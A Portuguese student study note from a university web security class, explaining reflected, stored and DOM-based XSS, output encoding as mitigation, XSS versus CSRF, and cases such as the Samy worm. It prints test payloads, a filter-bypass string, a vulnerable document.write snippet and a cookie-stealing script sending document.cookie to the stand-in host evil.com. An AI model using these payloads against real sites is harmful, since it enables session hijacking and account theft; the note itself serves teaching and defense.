**Anterior:** [[06 Controle de acesso]]

# XSS

*Nota atualizada em 2026-09-29 com a transcrição real da aula (`transcripts/raw/0007-aula-2909-xss.md`) — a versão anterior era baseada só no slide oficial `0x06-injecao-de-HTML-JS-full.pdf`, escrita um dia antes da aula acontecer. O professor confirmou em aula que SQL Injection e CSRF são os próximos tópicos (<mark style="background: #d9d9d9;">não entram nesta prova, mas "ainda que não caia nessa prova, vai cair na próxima aula" — não dá pra estudar segurança web sem eles</mark>).*

XSS (Cross-Site Scripting) é sobre a aplicação devolver, na própria resposta HTTP, um dado de entrada que o navegador da vítima interpreta como código executável — diferente de [[06 Controle de acesso|controle de acesso]], que é sobre autorização.

No nível de abstração mais alto, falhas de injeção de código se dividem em dois grupos conforme quem **processa/executa** o código injetado:
- **Injeção do lado do cliente**: o atacante injeta código executado pelo **navegador** da ivítima, dentro do contexto da aplicação vulnerável.
  - Exemplos: HTML, CSS, JavaScript.
- **Injeção do lado do servidor**: o atacante manipula a **geração** de código a ser executado pelo servidor.
  - Exemplos: SQL, comando de SO, template engines, GraphQL, SMTP, XML, e qualquer outra tecnologia com geração dinâmica de código no backend.

Dentro da injeção client-side, a literatura de segurança consagrou três variantes: **refletida**, **persistida** e **DOM-based**.

## XSS Refletido

Definição: acontece quando, a partir de dados informados pelo cliente, é possível manipular a resposta HTTP de modo a incluir código HTML/JavaScript arbitrário. A distinção pedagógica que o professor enfatizou em aula: **você nunca precisa tocar no seu próprio DOM pra atacar alguém**. Se você editar sua própria página, você só muda a sua própria experiência — mas se você manda um link pra outra pessoa, e a requisição dela devolve algo que você inseriu nesse link, você nunca precisou tocar no navegador dela diretamente. É essa diferença que torna o ataque possível a distância.

Walkthrough usado em aula, domínio fictício `theffz.net`, um endpoint de busca:

**1. Baseline — requisição normal:**

```
GET /buscar.do?busca=teste123 HTTP/1.1
```
```
Você buscou por: teste123
```

Comportamento normal, sem indício de vulnerabilidade ainda.

**2. Teste de injeção HTML — o teste decisivo:**

```
GET /buscar.do?busca=<b>teste123</b> HTTP/1.1
```

Se a resposta renderiza "teste123" em negrito em vez de mostrar as tags literalmente, já é injeção de HTML — ainda que pareça inofensiva nesse estado.

**3. Teste de execução de código — prova definitiva:**

```
GET /buscar.do?busca=<script>alert(1)</script> HTTP/1.1
```

### O ataque completo: sequestro de sessão, explicado literalmente linha por linha

Cenário: o atacante controla `evil.com`; a vítima usa `theffz.net`. O atacante forja um link e induz a vítima a clicar. Payload usado em aula:

```html
<script>window.location="https://evil.com/a.php?c="+document.cookie</script>
```

O professor recusou pular etapas nessa explicação — a reconstrução, componente por componente:

- `window` é a janela/aba do navegador atualmente aberta em `theffz.net` (foi a resposta desse domínio que trouxe o script).
- `window.location` é a URL onde essa janela está. Atribuir um novo valor a ela dispara uma nova navegação — e essa é a **única forma** de redirecionar via JavaScript numa aplicação web: não existe "comando" pra isso fora do protocolo HTTP, só uma nova requisição disparada pelo próprio navegador.
- O valor atribuído concatena a string fixa `"https://evil.com/a.php?c="` com o resultado de `document.cookie`.
- `document` é o DOM da página aberta **naquele momento** — o DOM de `theffz.net`, porque foi lá que o script foi injetado e executado. Logo, `document.cookie` retorna os cookies acessíveis via JS **daquele domínio especificamente**.
- Resultado: o navegador da vítima dispara uma nova requisição HTTP, de `theffz.net` **pra `evil.com`**, levando o cookie de sessão embutido na query string — uma requisição *cross-site*, dado de uma origem entregue a outra através de um script injetado. É essa técnica, literalmente, que dá nome a "cross-site scripting".

**Nuances discutidas em aula:**
- **HttpOnly mitigaria isso?** Sim, especificamente esse payload — se o cookie for `HttpOnly` (atributo detalhado em [[04 Gerenciamento de sessão]]), `document.cookie` não vai incluí-lo (o navegador retém cookies HttpOnly do acesso via JS), então o valor exfiltrado fica vazio pra esse cookie. Mas isso **não corrige o XSS** — só neutraliza essa forma específica de exploração.
- **Esse payload é "muito primitivo".** O mesmo princípio permite algo muito mais poderoso: o script injetado pode fazer requisições completas pra `theffz.net`, capturar as respostas e mandar pra `evil.com`, repetidamente — o atacante literalmente **navega através do usuário na aplicação alvo**, agindo como ele via o script injetado, **mesmo com `HttpOnly` ativo** (porque nesse modelo o atacante nunca precisa do valor do cookie em si, só precisa que o código continue rodando no navegador da vítima). Existe framework pronto pra isso: **BeEF** (Browser Exploitation Framework).
- **Isso é phishing?** Não — phishing é só a técnica de **entrega/engano** (induzir o clique). O bug real mora em `theffz.net`, na falta de tratamento de saída, independente da técnica de engenharia social usada para entregar o link.
- **Causa raiz, na formulação exata do professor**: <mark style="background: #b3d9ff;">"a aplicação não está distinguindo o que é dado do que é código."</mark>

## XSS Persistido

Acontece quando o atacante consegue **cadastrar na aplicação vulnerável** um payload de HTML/JS que fica salvo, e que **eventualmente** é servido pra qualquer usuário que acesse aquele dado depois — não só para quem cadastrou. A mecânica de fundo é idêntica à do refletido; muda só **quando e onde** o dado é processado: no refletido, requisição→resposta já inclui o payload na mesma interação; no persistido, requisição→dado salvo→**uma requisição posterior**, de qualquer usuário, recupera e entrega esse dado.

Exemplo usado em aula: `blog.php?id=10`, com campo de comentário.
1. Usuário A (atacante) posta um comentário contendo `<script>...</script>`; a aplicação salva.
2. Em algum momento, usuário B acessa `blog.php?id=10` normalmente — sem ter clicado em nenhum link malicioso — e a resposta inclui o comentário injetado, que executa no navegador de B a partir daí.

Frase de fechamento, repetida quase idêntica ao slide oficial: <mark style="background: #b3d9ff;">**"todos os ataques possíveis na variante refletida também estão na variante persistida"**</mark> — só muda a forma de entrega do payload.

## XSS DOM-based

O professor declarou uma reserva pessoal explícita sobre essa categoria: <mark style="background: #b3d9ff;">*"eu pessoalmente não gosto muito de colocar [DOM-based] no mesmo recorte [que refletido/persistido], porque a natureza do problema não é a mesma."*</mark> Ainda assim ensina a classificação de três variantes porque "a literatura se consagrou" com ela.

A explicação dele parte do modelo de arquitetura da aplicação:
- No modelo **tradicional** (o mesmo do refletido/persistido): o cliente faz requisição com parâmetros; o **backend** processa a lógica e devolve uma página HTML/JS completa, pronta pra renderizar.
- No modelo de **SPA (Single Page Application)**: o cliente recebe, uma vez, o conjunto de recursos (HTML, JS, imagens) pra montar a aplicação inteira. Interações seguintes não pedem HTML novo — pedem **dados** (JSON) via requisições assíncronas, e é o **próprio JavaScript já carregado no cliente** que usa esses dados para atualizar a página, escrevendo diretamente no DOM.

É exatamente nesse ponto que o DOM-based aparece: quando o script do lado cliente pega um dado — da própria URL da página (ex.: um fragmento depois de `#`), ou de um JSON vindo do backend numa chamada assíncrona — e faz manipulação incorreta desse dado ao montar o conteúdo da página.

A diferença central, na formulação do professor: <mark style="background: #fff3a3;">**não é a forma como o dado é tratado que separa as três variantes — é a forma como a página é montada, e quem monta ela.**</mark> No refletido e no persistido, é o **servidor** que monta o HTML/JS a ser executado. No DOM-based, é o **próprio cliente** que monta, a partir de um dado que ele mesmo obteve.

O livro-texto (*The Web Application Hacker's Handbook*, 2ª edição, capítulo 12 — referência confirmada em aula) desenvolve essa categoria com mais profundidade que o slide, com a mesma conclusão por outro ângulo: nos outros dois tipos, o servidor participa ativamente, incluindo o dado na resposta; no DOM-based, **o servidor nunca vê o payload em nenhuma forma** — o script já carregado é que lê a URL (via `document.location`) e escreve o valor no DOM (ex.: via `document.write()`), sem passar pelo servidor de novo. Exemplo do livro:

```javascript
<script>
    var url = document.location;
    url = unescape(url);
    var message = url.substring(url.indexOf('message=') + 8, url.length);
    document.write(message);
</script>
```

Um atacante que forja uma URL com JavaScript no lugar do valor de `message` consegue que esse código seja escrito e executado na página, mesmo o servidor nunca tendo enviado esse valor na resposta:

```
http://mdsec.net/error/18/Error.ashx?message=<script>alert('xss')</script>
```

O livro classifica DOM-based como **mais parecido com o refletido do que com o persistido** — a exploração também depende de induzir a vítima a acessar uma URL forjada. A diferença é só *onde* o código é interpretado: no refletido, o servidor devolve o payload na resposta; no DOM-based, o payload nunca sai do lado cliente.

### Comparação rápida entre as três variantes

| Critério | Refletido | Persistido | DOM-based |
|---|---|---|---|
| **Onde o payload entra** | Na própria requisição (parâmetro da URL) | Salvo no banco de dados da aplicação (ex.: comentário) | Num dado que o cliente já tem (URL, `#fragmento`, JSON de uma resposta assíncrona) |
| **O servidor chega a ver o payload?** | Sim — está na requisição e ele o ecoa de volta na resposta | Sim — foi salvo e é servido de volta depois | <mark style="background: #fff3a3;">**Não, nunca**</mark> — nem na entrada nem na saída, em nenhum momento |
| **Quem monta a página com o payload dentro** | O **servidor**, na mesma resposta | O **servidor**, numa resposta posterior, pra qualquer visitante | O **próprio JavaScript do cliente**, já carregado, escrevendo no DOM |
| **A vítima precisa clicar num link malicioso?** | Sim, sempre | Não — basta acessar a página normalmente | Sim, geralmente (parecido com o refletido nesse ponto) |
| **Exemplo usado em aula/livro** | `buscar.do?busca=<script>...` | Comentário malicioso salvo em `blog.php?id=10` | `document.location` lido e escrito via `document.write()`, sem nenhuma requisição nova ao servidor |

**Regra prática pra distinguir na hora da prova** (dedução direta da tabela acima, não é uma frase do professor): se você abrir o "ver código-fonte" da página (o HTML *bruto* que o servidor mandou, antes de qualquer JavaScript rodar) e o payload já estiver lá dentro, é refletido ou persistido — o servidor participou. Se o payload só aparece depois, inspecionando o DOM *já renderizado* pelo navegador (nunca no HTML bruto), é DOM-based — o servidor nunca teve contato com aquele valor. É exatamente essa ausência de participação do servidor que faz o professor evitar colocar DOM-based "no mesmo recorte" dos outros dois: refletido e persistido são, no fundo, o mesmíssimo bug (o servidor não trata a saída); DOM-based é um bug de *outro lugar* (o JavaScript do cliente), que só existe por causa de como aplicações SPA são construídas.

## Mitigação: a origem histórica do HTML Entities, e "problema de validação de saída"

**Abordagem errada, descartada em aula:** simplesmente remover/filtrar tags como `<script>` na entrada. Dois problemas apontados:
1. **É contornável** — um texto como `<scr<script>ipt>` pode colapsar de volta pra `<script>` depois de uma remoção ingênua da tag interna.
2. **Nem sempre é viável** — em alguns cenários a aplicação **precisa** permitir HTML/código de verdade (o professor cita sites como o StackOverflow, que precisam exibir blocos de código formatados); bloquear tudo não é opção em todo contexto.

**A origem histórica, contada em aula:** Tim Berners-Lee e sua equipe, criando a primeira versão da web no CERN (fim dos anos 80), tentaram escrever a primeira página HTML contendo, como texto de exemplo, a própria tag `<html>` — ensinando o leitor a escrever HTML. O navegador, claro, interpretou aquele texto como uma tag real, não como texto a ser exibido: exatamente o mesmo problema estrutural do XSS, o navegador não sabe diferenciar dado de código. A solução inventada ali foi o mapeamento de **HTML Entities** — `<` como `&lt;`, `>` como `&gt;`, `&` como `&amp;` — permitindo exibir esses caracteres como texto literal sem que o navegador os interprete como marcação.

**A formulação central do problema**, dita de forma enfática em aula: <mark style="background: #b3d9ff;">*"pelo amor de Deus, não ache e não diga que o XSS é um problema de validação de entrada — é um problema de validação de SAÍDA."*</mark> Quando o dado chega no backend, não importa se ele "parece" HTML — o backend não interpreta HTML de verdade. O problema surge no momento em que o servidor **devolve** esse dado pro cliente sem diferenciar o que deveria ser exibido do que deveria ser interpretado.

**Correção demonstrada em aula:** aplicar uma função que converte os caracteres especiais (incluindo aspas) do parâmetro refletido em entidades HTML antes de devolver na resposta — fazendo com que o valor seja sempre tratado como dado, nunca como código, independente do que o usuário digitou.

**Aside sobre encoding — não confundir os dois contextos:** URL encoding (`%3D` para `=`, `%2B` para `+`, `%2F` para `/`) resolve ambiguidade de transporte na própria URL/query string; HTML Entities resolve o problema de exibição segura no corpo HTML. São dois encodings para dois problemas diferentes — usar um no lugar do outro não protege nada.

**Aside sobre onde aplicar o encoding:** encodar no cliente exige confiar que o framework front-end vai sanitizar corretamente; encodar no servidor é mais seguro, mas corre o risco de o framework do lado servidor já fazer algum encoding por padrão, gerando *double encoding* se você também encodar manualmente.

## XSS vs. CSRF: a distinção que mais se repete em prova real

*Esta seção não vem do slide nem da aula de hoje — vem de duas provas reais de anos diferentes (`provas-passadas/`), que testaram exatamente a mesma distinção. Registrando aqui porque é o padrão de prova mais recorrente sobre XSS encontrado até agora, e porque o próprio professor confirmou hoje que CSRF é o próximo tópico da disciplina.*

- **AV1 2023.1, Q07**: "Do ponto de vista técnico, tudo que é possível realizar com um XSS é possível realizar com um CSRF?"
- **AV1 2024.1, Q04**: "CSRF e XSS, em última instância são vulnerabilidades que possuem a mesma causa raiz. Esta afirmação é verdadeira ou falsa? Justifique." — gabarito oficial (`provas-passadas/gabarito-av01-2024-1.md`): **Falsa**.

A pegadinha é sempre <mark style="background: #ffb3b3;">"quem confia em quem, e na direção errada"</mark>:

- **XSS**: <mark style="background: #ffb3b3;">o *navegador* confia no *servidor*.</mark> A causa raiz é a falta de sanitização/encoding de dados do usuário que a aplicação depois renderiza no HTML — o navegador executa esse dado como se fosse código legítimo do site.
- **CSRF**: <mark style="background: #ffb3b3;">o *servidor* confia no *navegador*.</mark> A causa raiz é o servidor assumir que qualquer requisição chegando com o cookie de sessão correto foi intencionalmente disparada pelo usuário — mas o navegador anexa cookies automaticamente a qualquer requisição pro domínio, então um site malicioso consegue "forçar" essa requisição a partir de qualquer lugar, sem precisar injetar nada na aplicação vulnerável.

A resposta pra 2023.1 Q07 sai direto dessa distinção: **não é uma via de mão dupla**. CSRF é blind por construção — a Same-Origin Policy impede o atacante de ler a resposta da requisição forjada, ele só consegue disparar a ação. XSS não tem essa limitação: o código roda dentro da própria origem da aplicação, então consegue ler o DOM, ler cookies sem `HttpOnly`, montar requisições e **ler as respostas**. Ou seja, tudo que o CSRF faz (disparar uma ação em nome da vítima), o XSS também faz — e mais — mas o inverso não vale: CSRF sozinho nunca executa código nenhum.

Isso também conecta com uma dúvida antiga registrada em `Dúvidas.md` (Downloads pessoais): se um atacante já tem XSS numa página, ele não precisa mais de uma requisição cega — o script injetado pode ler um eventual token anti-CSRF direto do DOM e montar a requisição completa via `fetch()`. XSS anula a defesa de token contra CSRF, exatamente por essa mesma quebra de premissa (o token pressupõe que o atacante não lê a página; um XSS bem-sucedido quebra essa premissa).

## Dois casos reais

**Google, 2018 (DOM-based)** — o campo de busca do Google, com autocompletar: a lógica de sugestão roda no **cliente**, não vem pronta do servidor. <mark style="background: #b3f0b3;">Uma otimização feita por um engenheiro específico introduziu um bug de DOM-based XSS nesse mecanismo. Segundo o professor em aula, o bug ficou ativo por cerca de **4 meses** na home page do Google antes de ser corrigido — a correção em si levou só ~2 horas depois de reportada.</mark> Atribuído a Masato Kinugawa (referência do slide oficial: vídeo "XSS on Google Search — Sanitizing HTML in The Client?", canal LiveOverflow).

**Samy Kamkar / MySpace, 2005** — <mark style="background: #b3f0b3;">o worm autorreplicante de Samy Kamkar, explorando XSS persistido no campo "Sobre mim" de um perfil, que se espalhou pra mais de um milhão de perfis em cerca de 20-24 horas, forçando o MySpace a sair do ar.</mark> O professor conectou esse caso de volta a uma aula anterior sobre geração de token de sessão (um bug teórico de 2001 no gerador de sessão do PHP, considerado só hipotético na época até Samy demonstrar na prática em 2010) e exibiu em aula um vídeo em que o próprio Samy conta a história — inclusive a consequência pessoal: sendo menor de idade na época, ele cumpriu prestação de serviço comunitário em vez de pena maior, e descreve o episódio como um ponto de virada de vida. (Fontes citadas no slide oficial: episódio 61 do podcast Darknet Diaries, código-fonte em `samy.pl/myspace/tech.html`.)

---

Referência bibliográfica confirmada em aula: *The Web Application Hacker's Handbook*, 2ª edição (Stuttard e Pinto), capítulo 12.

Cinco labs do PortSwigger, listados no slide oficial como exercício:
- [Reflected XSS into HTML context with nothing encoded](https://portswigger.net/web-security/cross-site-scripting/reflected/lab-html-context-nothing-encoded)
- [Stored XSS into HTML context with nothing encoded](https://portswigger.net/web-security/cross-site-scripting/stored/lab-html-context-nothing-encoded)
- [DOM XSS in document.write sink using source location.search](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink)
- [DOM XSS in innerHTML sink using source location.search](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-innerhtml-sink)
- [DOM XSS in jQuery anchor href attribute sink using location.search source](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-href-attribute-sink)

---
**Próxima:** [[00 Índice AV2]] (segunda prova: memory corruption; SQL Injection e CSRF ficam para depois)
